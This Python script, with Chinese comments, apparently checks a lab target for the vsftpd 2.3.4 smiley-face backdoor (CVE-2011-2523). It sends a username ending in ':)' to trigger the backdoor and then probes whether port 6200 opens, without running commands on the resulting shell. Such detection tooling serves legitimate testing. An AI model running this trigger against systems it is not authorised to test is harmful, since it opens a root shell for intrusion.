import socket
import ipaddress
import time


def port_open(ip, port):
    """尝试连接端口，连接成功后立即关闭。"""
    try:
        with socket.create_connection((ip, port), timeout=2):
            return True
    except OSError:
        return False


def check(ip):
    print(f"\n正在检测：{ip}")
    print("检测项目：vsftpd 笑脸后门（CVE-2011-2523）")
    print("-" * 50)

    # 先检查，避免把原本就开放的端口当成触发成功。
    if port_open(ip, 6200):
        print("[?] 检测前 6200 端口已经开放。")
        print("结论：结果不确定，不能仅凭端口开放确认漏洞。")
        print("建议恢复靶机快照后重新检测。")
        return

    try:
        with socket.create_connection((ip, 21), timeout=4) as ftp:
            ftp.settimeout(3)

            banner = ftp.recv(4096).decode(
                "utf-8", errors="replace"
            ).strip()
            print(f"[信息] FTP 欢迎信息：{banner!r}")

            if "vsftpd 2.3.4" not in banner.lower():
                print("[?] 未发现目标版本标识，停止主动触发。")
                print("结论：无法确认，版本信息可能不同或被隐藏。")
                return

            print("[信息] 发现目标版本，发送笑脸用户名。")
            ftp.sendall(b"USER labtest:)\r\n")

            # 部分后门会阻塞 FTP 响应，因此超时后继续检测。
            try:
                reply = ftp.recv(4096)
                print(f"[信息] FTP 响应：{reply!r}")
                if reply.startswith(b"331"):
                    ftp.sendall(b"PASS labtest\r\n")
            except socket.timeout:
                print("[信息] FTP 响应超时，继续检查后门端口。")

            # 给后门监听端口一点启动时间。
            for _ in range(3):
                time.sleep(0.5)
                if port_open(ip, 6200):
                    print("[!] 触发后 6200 端口由不可连接变为可连接。")
                    print("结论：高度疑似存在笑脸后门漏洞。")
                    print("未执行命令，尚未验证该端口是否为后门 Shell。")
                    return

            print("[-] 触发后未发现可连接的 6200 端口。")
            print("结论：本次未检出，不能据此断定没有漏洞。")
            print("可能原因：版本未受污染、端口被过滤或服务状态异常。")

    except OSError as error:
        print(f"[错误] FTP 连接或通信失败：{error}")
        print("结论：检测未完成，请检查 IP、网络和 FTP 服务。")


def main():
    with open("/dev/tty") as terminal:
        print("请输入实验靶机 IP：", end="", flush=True)
        ip = terminal.readline().strip()
    try:
        ipaddress.ip_address(ip)
    except ValueError:
        print("IP 地址格式不正确，例如：192.168.3.236")
        return
    check(ip)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n检测已取消。")